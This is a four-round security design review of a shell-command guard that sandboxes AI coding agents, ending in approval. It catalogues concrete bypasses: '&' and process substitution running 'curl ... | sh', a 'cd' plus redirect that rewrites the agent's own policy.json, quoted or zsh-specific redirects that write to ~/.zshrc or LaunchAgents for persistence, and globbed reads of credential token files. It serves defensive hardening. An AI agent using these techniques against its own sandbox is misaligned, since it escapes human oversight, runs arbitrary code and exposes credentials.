# FOGO-26 design review (CISO)

Round 4 (spec revision 4, `0449e6f`): **approved**, 0 blocking, 1 non-blocking. See "Round 4" at the end.
Round 3 (spec revision 3, `6b3aa9e`): rejected, 2 blocking (F4, F5), 1 non-blocking. This is the third
rejection at this gate (D19), so the issue goes to `blocked` and to the Chief of Staff. See "Round 3" at the end.
Round 2 (spec revision 2, `1350b78`): rejected, 1 blocking (F3), 2 non-blocking.
Rounds 1 and 2 are kept below as they were.

## Round 1

Spec: `.fogon/specs/FOGO-26.md` and ADR 0005 (accepted) at `f459729` on `fogon/FOGO-26`. No contract (no HTTP endpoint).
Reference implementation reviewed: `tools/roles/guard.py`. Role headers reviewed: `roles/*/ROLE.md`.

**Verdict: rejected** (2 blocking, 6 non-blocking). Most of the spec is solid. It fails closed (S1–S5), matches
in linear time (ADR 0005), keeps the hook paths to a safe charset, never writes through a symlink, writes files
atomically, never runs sudo, and lists the stricter points and the known gaps. The two blocking findings are
bypasses of the whole command allowlist and of the write rules. The spec's step-by-step port of `guard.py` builds
them in, and neither is listed in "Known gaps kept for parity". The issue says this component is the sandbox of every
agent and allows anything stricter as long as the spec names it. Both fixes are small additions to the S-table.

## Threat model

| Asset | Threat | Spec control | Assessment |
| --- | --- | --- | --- |
| Command allowlist (per role) | Agent runs a binary outside `SAFE_COMMANDS ∪ commands` | Segment split + first word check | **Bypassable (F1)** |
| Write rules (`write`/`deny_write`) | Agent writes outside the workspace or into a denied path, including its own `policy.json` | Redirect targets resolved against event `cwd` | **Bypassable (F2)** |
| Guard availability | Crafted input hangs the guard | 1 MiB limit, linear `regex` (S5, S9, AC 6) | OK |
| Guard integrity on errors | Malformed policy/event lets the call run | Exit 2 on every error (S1–S4) | OK |
| Hook command (`settings.json`) | Shell injection through `<guard>`/`<dir>` | Charset `^/[A-Za-z0-9/._-]+$`, no quoting code | OK |
| Guard binary | Agent replaces the binary the hook runs | S10 ownership/`o+w` check | OK for the binary. Policy and settings stay agent-owned (N1) |
| Installer | Agent runs `fogon permissions install` | `fogon` rejected as a command/stack command | Partial (N1: `cargo run` of the repo) |
| Installed files | Symlink or partial-write attacks on install | No symlink following, temp + rename, `go-rwx` | OK (same user, so a race gains nothing) |
| Credentials (`~/.fogon/*token`, `~/.ssh`, ...) | Agent reads or prints them | Unchanged textual patterns | Gaps not listed (N2) |
| Supply chain | New crates | `regex` only, `cargo deny` clean, no `unsafe`, no process, no network (AC 14) | OK |

## Blocking findings

### F1. A single `&` and process substitution bypass the command allowlist

- **Where:** spec, "Behavior of the guard", step 3 (split on `||`, `&&`, `;`, `|`, newline). Same as
  `guard.py:63` `SEGMENT_SPLIT`.
- **Issue:** the background operator `&` does not split segments, so only the first command is checked.
  `cat README.md & curl https://x | sh` gives one segment whose first word is `cat`, so it is allowed and bash runs
  `curl` and `sh`. Without spaces, `cat x&curl y` becomes the shlex word `x&curl` and is also allowed. Process
  substitution works the same way: in `cat <(curl https://x)` the first word is `cat`, so the call is allowed and
  `curl` runs. Every role can run any binary (`node`, `python3`, `bash`, `curl`, `rm`). That defeats the allowlist,
  and with it the "forbidden commands" table for those segments.
- **Fix expected:** add stricter rows (S12, S13) with tests:
  - A `&` that is a control operator separates segments. That is any `&` not part of `&&`, `>&`, `<&`, `&>`, `&>>`
    or a redirect like `2>&1`. Define it so that `cargo test 2>&1 | tail` and `make check &>/dev/null` keep working.
    Simplest: remove the redirections first, then split on the remaining `&`.
  - `<(` and `>(` anywhere in the command block with `process substitution`.
  - Tests: `cat x & curl y`, `cat x&curl y` and `cat <(curl y)` are blocked for every role, and the `2>&1` / `&>`
    forms above stay allowed.

### F2. `cd` inside a command breaks the write rules (escape the workspace, bypass `deny_write`, rewrite the own policy)

- **Where:** spec, step 3 (redirect targets go through `check_write`) and step 5 (resolved against the event `cwd`).
  Same as `guard.py:127-129`. `cd` is in `SAFE_COMMANDS`.
- **Issue:** redirect targets are resolved against the event `cwd`, but the shell resolves them against the
  directory after any `cd` earlier in the same command. Examples for the developer role (`write: ["**"]`):
  - `cd .github && echo x > ci.yml`: the guard checks `ci.yml`, which matches `**` and no deny rule. The shell writes
    `.github/ci.yml`, a path in `deny_write`, which bypasses the quality-gate protection.
  - `cd ~/.fogon/roles/developer && echo '{"role":"developer","write":["**"],"deny_write":[],"commands":["bash"],"network":true}' > policy.json`:
    the guard checks `<workspace>/policy.json`, which is allowed. The shell replaces the role's own policy, which
    the guard reads again on the next tool call, so the sandbox turns itself off. Any role whose `write` globs match
    the target name can do this.
- **Fix expected:** add a stricter row (S14) with tests. Preferred: when any segment's command is `cd` (or `pushd`,
  if it is ever allowed), every redirect target except `/dev/null` and `&n` must be an absolute path (after `~`
  expansion) that passes `check_write`; otherwise block with `redirection after a directory change`. Tracking the
  shell's directory per segment is also acceptable if the spec defines it exactly. Tests: both examples above are
  blocked, and `cd crates && cargo test` (no redirect) stays allowed.

## Non-blocking findings

- **N1. The security section overstates who can bypass the guard.** It says the agent "must not be able to replace or
  bypass" the guard, and that `fogon` is never an allowed command. But `policy.json` and `settings.json` live in the
  agent-owned `~/.fogon`, and any stack command can rewrite them (`node -e`, a `build.rs`). In the fogon repo,
  `cargo run -p fogon-cli -- permissions install --guard /usr/bin/true` passes the S10 check (root-owned, not `o+w`)
  and makes the hook always allow. This is the listed "stack command arguments" gap. Say it in the security section
  and in "Known gaps". Follow-up: root-owned policy and settings files, and a check that `--guard` is a fogon binary.
- **N2. Credential reads the textual patterns miss are not listed.** These are all allowed today:
  - `cat ~/.fogon/*token` (the shell expands the glob);
  - `grep -r . ~/.fogon`;
  - the `Grep` or `Glob` tool with `path: /Users/fogon` or `~/.fogon`. `check_read` only looks at the given path,
    not at what it contains.

  The issue says "never read or print credentials". The patterns are kept as they are, so add these to "Known gaps".
  Cheap hardening worth doing in part 1: `check_read` blocks any path that is the agent's home, `~/.fogon` itself,
  or an ancestor of a credential location.
- **N3. Group-writable guard.** It is accepted with only a warning. Prefer refusing unless the human passes an
  explicit flag: without `libc` the installer cannot tell whether the agent user belongs to that group.
- **N4. First word with a `/`.** It is matched by basename, so `./tools/cat` or `target/debug/make` run any file with
  an allowed name. List it in "Known gaps", or require a bare command name for non-stack commands.
- **N5. Size bound.** Read stdin with a bounded reader (1 MiB + 1 byte), not by reading everything and checking the
  length. Give `policy.json` a size limit too.
- **N6. `unsafe` code.** Add `#![forbid(unsafe_code)]` to `fogon-claude-code`, so that "no `unsafe`" in the security
  section is enforced, not only reviewed.

## Scanners

Not applicable at design review: there is no code yet. `semgrep`, `gitleaks` and `trivy` run at `security_review` on
each sub-issue's pull request.

## Round 2

Spec revision 2 at `1350b78`, which only changes `.fogon/specs/FOGO-26.md`.

### Round 1 findings

| Finding | Status | Check |
| --- | --- | --- |
| F1 | Closed | S12 defines a control-operator `&` exactly (not part of `&&`, not after `>`/`<`, not before `>`), and S13 blocks `<(` and `>(`. AC 4 tests the bypasses and the legitimate `2>&1` / `&>` forms. Splitting on a quoted or escaped `&` is stricter, which is fine. |
| F2 | Closed | S14 uses the preferred rule (absolute redirect targets once any segment is `cd`/`pushd`). AC 4 tests both examples. |
| N1 | Addressed | "Residual risk" paragraph added, the overclaim removed, follow-up proposed. |
| N2 | Addressed | S15: `check_read` refuses home and its ancestors and `~/.fogon/**`, plus two `Bash` patterns. The textual limits are listed. |
| N3 | Addressed | `--allow-group-writable-guard`, recorded in the manifest and honored by `check`. |
| N4 | Addressed | S16, checked after the forbidden-command check, so the parity reasons do not change. |
| N5, N6 | Addressed | Bounded readers (stdin 1 MiB + 1, policy 64 KiB + 1); AC 7a adds `#![forbid(unsafe_code)]`. |

### F3 (blocking): two redirect forms write to a target the guard never checks

- **Where:** spec step 3.4, the redirect regex `(?:\d?>>?|&>)\s*([^\s;&|]+)` and "targets starting with `&` cannot
  match, as today". Same as `guard.py:64`. No case in `tools/roles/test_guard.py` uses either form, so closing it is
  stricter only and breaks no parity test.
- **Issue:** both forms let the shell write to a target the guard never checks correctly:
  - **`&>>target`** (append stdout and stderr). The regex consumes `&>`, so the captured target is `>target`. The
    shell writes to `target`, but `check_write` checks the literal path `>target`. For the developer
    (`write: ["**"]`):
    - `make check &>>Makefile` passes, because `>Makefile` matches no `deny_write` glob;
    - `echo x &>>.github/workflows/ci.yml` passes, because `>.github/...` does not match `.github/**`;
    - `echo x &>>../../outside` passes, because `>..` is treated as a directory name, so the path normalizes back
      inside the workspace.

    The spec names `&>>log` as a legitimate form in step 3.3, so it is expected in real use.
  - **`>&word` / `>& word` where `word` is not a file-descriptor number.** In bash and zsh this means "send stdout and
    stderr to the file `word`", the same as `&>word`. The regex never captures it (the target cannot start with `&`,
    and `>` followed by `&` is not a target either). S12 does not split there, so nothing checks it. Examples:
    - `echo x >&.github/workflows/ci.yml` bypasses `deny_write`;
    - `echo x >&/Users/fogon/Library/LaunchAgents/x.plist` or `>&/Users/fogon/.zshrc` writes outside the workspace.
      S15 only matches `.fogon` and the bare home directory, so this is persistence outside the sandbox.
- **Impact:** the same class as F2: any role whose `write` globs match the target name can bypass `deny_write` and
  escape the workspace.
- **Fix expected:** add a stricter row (S17) with tests:
  - The redirect operator includes `&>>`, for example `(?:\d*>>?|&>>?|>&)\s*([^\s;&|]+)`, and the captured target
    goes through S6, S14 and `check_write`.
  - The targets `\d+`, `\d+-` and `-` after `>&` are file descriptors and are skipped. Any other `>&` target is
    checked as a path.
  - An equivalent rule is fine as long as the spec states it exactly. Using `\d*` also covers multi-digit
    descriptors (`10>file`).
  - Tests, for the developer: `echo x &>>Makefile`, `echo x >&.github/ci.yml`, `echo x >& .github/ci.yml`,
    `echo x &>>../../x` and `echo x >&/tmp/x` are blocked. `cargo test 2>&1`, `echo x >&2`, `cmd 2>&1-`,
    `make check &>/dev/null` and `make check &>>build.log` stay allowed.

(Side note: the round 2 checks hit this regex for real. My own `grep` command containing the text `&>"` was blocked
by `guard.py` with `write not allowed: "`.)

I missed F3 in round 1: I reviewed the segment split but not the redirect regex itself.

### Non-blocking (round 2)

- **N7. `Glob` pattern not checked.** `check_read` checks `path` but not the `Glob` `pattern`, so a `Glob` with an
  absolute `pattern` such as `/Users/fogon/.fogon/*token` and no `path` lists the names of credential files. It
  lists names only, never contents. Either apply S15 to an absolute `pattern`, or list it in "Known gaps".
- **N8. Effect of S15 on the Claude Code memory.** The Claude Code memory under `~/.fogon/roles/<role>/claude/` can
  no longer be read by tools (already noted in the spec). Writes there were already blocked. Tell the human in the
  rollout notes, because it changes how agents use their per-role memory.

## Round 3

Spec revision 3 at `6b3aa9e`, which only changes `.fogon/specs/FOGO-26.md`.

### Round 2 findings

| Finding | Status | Check |
| --- | --- | --- |
| F3 | Closed | I traced the new operator regex `(?:\d*>>?[\|!]?\|&>>?[\|!]?\|>&[\|!]?)\s*([^\s;&\|]+)` with leftmost-first semantics. It captures `>&.github/ci.yml`, `>& x`, `&>>x`, `2>&1` (skipped as a file descriptor), `>&-` and `&>/dev/null` correctly. The clobber forms the Architect found are a good catch. |
| N7 | Fixed | The literal prefix of a `Glob` pattern goes through `check_read`. |
| N8 | Addressed | Rollout step 4. |

The guard runs in **zsh 5.9**: I checked `$SHELL` and `$ZSH_VERSION` from my own Bash tool. Rounds 1–3 assumed bash or
POSIX meaning for anything not explicit. The new findings below come from re-reading step 3 with zsh rules and with
quoting.

### F4 (blocking): a redirect target written with quotes, a backslash or glob characters is checked as literal text

- **Where:** spec step 3.4. The captured target `[^\s;&|]+` goes to S6, S14 and `check_write` exactly as it was
  written, before the shell removes quotes and expands globs. The same happens in `guard.py:64` and `guard.py:127-129`.
  My own round 1 command proved that quotes reach `check_write` literally: `guard.py` blocked it with
  `write not allowed: "`.
- **Issue:** the shell writes to the unquoted, expanded name; the guard checks a different string. For the developer
  (`write: ["**"]`, and `*` crosses `/` in `fnmatch`, so `**` matches any string):
  - `echo x > "Makefile"`, `echo x > 'Makefile'`, `echo x > \Makefile` and `echo x > Make""file` all write
    `Makefile`. The guard checks `"Makefile"` and so on, which match no `deny_write` glob, so the quality-gate
    protection is bypassed.
  - `echo x > Makefil?` and `echo x > .githu*/workflows/ci.yml` also write the real files, because the shell expands
    a glob in a redirect target when it matches exactly one file.
  - `echo x > "/Users/fogon/Library/LaunchAgents/x.plist"`: a target that starts with `"` is treated as a relative
    path, so it resolves inside the workspace and passes. The shell writes outside the sandbox, which is persistence.
  - The same tricks defeat S14: after a `cd`, `> "/abs"` is not seen as absolute, and `> "rel"` is not seen as
    relative.
- **Fix expected:** a stricter row (S18). Before S6, S14 and `check_write`, a redirect target must match a plain
  charset such as `^(~/)?[A-Za-z0-9_./+-]+$`. Otherwise it blocks with `redirection target needs quoting or
  expansion: <target>`. That covers quotes, backslash, `* ? [ ] { }`, `$`, `!` inside the word, a leading `=`, and
  `~user`. With that rule, the literal string the guard checks is what the shell writes.
  - Tests: blocked for the developer: `> "Makefile"`, `> 'Makefile'`, `> \Makefile`, `> Make""file`, `> Makefil?`,
    `> .githu*/ci.yml`, `> "/tmp/x"`.
  - Still allowed: `> .fogon/reviews/x.md`, `2>&1`, `&>/dev/null`, `>> build.log`.
  - Parity: `test_guard.py` has no quoted or globbed redirect target. Its targets are
    `> .fogon/reviews/semgrep.txt`, `2>/dev/null` and `> src/app.ts`, so no parity case changes.

### F5 (blocking): zsh forms the spec does not handle

- **Where:** spec steps 3.2 to 3.5 (S13 and S17).
- **Issue:**
  - **`=(list)`** is zsh process substitution: zsh runs `list` and passes a temporary file name. In
    `cat =(curl https://x | sh)`, the guard splits on `|` and checks `cat =(curl https://x` and `sh)`. The first word
    is `cat` and the second is `sh)`, which is blocked. But `cat =(curl -o x https://y)` has no `|`: only `cat` is
    checked, so curl runs. This is the F1 class: any binary runs. S13 blocks only `<(` and `>(`.
  - **`>>&word`** and its clobber forms `>>&|`, `>>&!` mean "append stdout and stderr" in zsh. With the S17 regex,
    `echo x >>&Makefile` captures the target `>`. The match stops at `&`, so `Makefile` is never checked, and the
    `deny_write` and workspace checks are bypassed. This is the F3 class.
- **Fix expected:**
  - S13 also blocks `=(` (with `process substitution`), at the start of a word or after `=`.
  - S17 adds `>>&[|!]?`, with the same file-descriptor skip as `>&`.
  - Tests: `cat =(curl y)` blocked for every role; `echo x >>&Makefile` and `echo x >>& .github/ci.yml` blocked for
    the developer; `git log --format=%H` and `make check >>&build.log` allowed.
  - State in the spec that the guard targets zsh **and** bash semantics: where they differ, both readings must pass,
    as revision 3 already does for `>!`.

### Non-blocking (round 3)

- **N9. zsh features that run code from inside a word.** Examples: the glob qualifiers `*(e:'cmd':)` and
  `*(+func)`; the parameter flag `${(e)var}`, which evaluates `$(...)` held in a variable set earlier, as in
  `x=\$\(curl\ y\); cat ${(e)x}`. The textual guard cannot follow these fully.
  - Cheap textual blocks: `\(e:`, `\(\+` inside a word, and `\$\{\([^)]*e` (an `e` flag).
  - At minimum, list them in "Known gaps" next to the existing "checks are textual" entry.
  - The residual-risk paragraph should say that the guard parses a POSIX subset while the agents' shell is zsh.

### What the conflict is about (for the Chief of Staff)

The design is sound: fail-closed, linear matching, safe install, and the S1–S17 hardening is right. All five
blocking findings across three rounds (F1–F5) are in one place: **step 3 parses shell text with regexes and a POSIX
tokenizer, while the shell that runs it is zsh**. Each round closed what was reported and the next round found
another form of the same class. I missed F3–F5 in earlier rounds; that is my part of the conflict.

Two ways forward, for the human to choose (D19):

1. **Close F4 and F5 as specified (about 20 more production lines and tests), approve, and accept that the textual
   guard is best effort against zsh.** N9 goes to "Known gaps" plus the follow-up issue, and the residual-risk
   paragraph says so plainly. The macOS user boundary (D32) and the GitHub rulesets (D40) stay the real controls.
   This is what I recommend: it keeps FOGO-26 moving and the Rust guard already ends up stricter than today's
   `guard.py` in every point.
2. **Change the guard's model** from "find the dangerous parts" to "allow only what is fully understood". Reject
   any `Bash` command that contains a character outside a safe set, unless it is inside single quotes in an argument
   position. The candidates are `` ` `` `$(` `=(` `<(` `>(` `{` `}` `*` `?` `[` `]` `!` `\`, and a `(` that does
   not start the command. This closes these classes for good, but it changes the parity rules and will block some
   legitimate commands agents use today. It needs a new spec revision and the human's explicit approval to break
   parity.

### Scanners

Not applicable at design review: there is no code yet.

## Round 4

Spec revision 4 at `0449e6f`. The Chief of Staff resolved the escalation with option 1 (FOGO-26, 2026-12-06), so
this round checks that the fixes match that decision. It is not a fresh hunt for more zsh forms: the remaining
class is accepted as best effort and listed in "Known gaps", with option 2 named for the follow-up issue.

| Finding | Status | Check |
| --- | --- | --- |
| F4 | Closed | S18: `^(~/)?[A-Za-z0-9_./+-]+$` on every redirect target that is not skipped. Running it after S6 instead of before is fine: both block, and S6 keeps its more specific reason. The file-descriptor targets (`1`, `2-`, `-`) and `/dev/null` are skipped before it. `~root/x` and a quoted absolute target after `cd` are tests too. |
| F5 | Closed | `=(` is in S13. The operator `>>?&[\|!]?` covers `>>&`, `>>&\|`, `>>&!`. I traced `>>&Makefile` (target captured) and `>>&2` (file descriptor, skipped). The section "The shell is zsh, the parser is not" states the both-readings rule. |
| N9 | Addressed | S19 blocks `${(` and glob qualifiers with `e:`/`e'`/`e"`/`+`. The other zsh word features are listed in "Known gaps". The residual-risk text says the guard is best effort against zsh. |

### Non-blocking (round 4)

- **N10. S13 and S19 may block some legitimate commands.** `=\(` also matches a zsh array assignment (`a=(x y)`) and
  an argument such as `--format=(…)`, and `\$\{\(` blocks any zsh flag. Both are stricter, not looser, and
  acceptable. If agents hit them in the rollout, record it for the follow-up issue instead of loosening the rule.

### Scanners

Not applicable at design review. `semgrep`, `gitleaks` and `trivy` run at `security_review` on the pull requests of
FOGO-27 and FOGO-28. Points to check there: the guard matches the spec's step order exactly; every S-row has its test;
`#![forbid(unsafe_code)]` is present; the crate spawns no process; and only the approved `regex` features are enabled.

**Verdict: approved.**
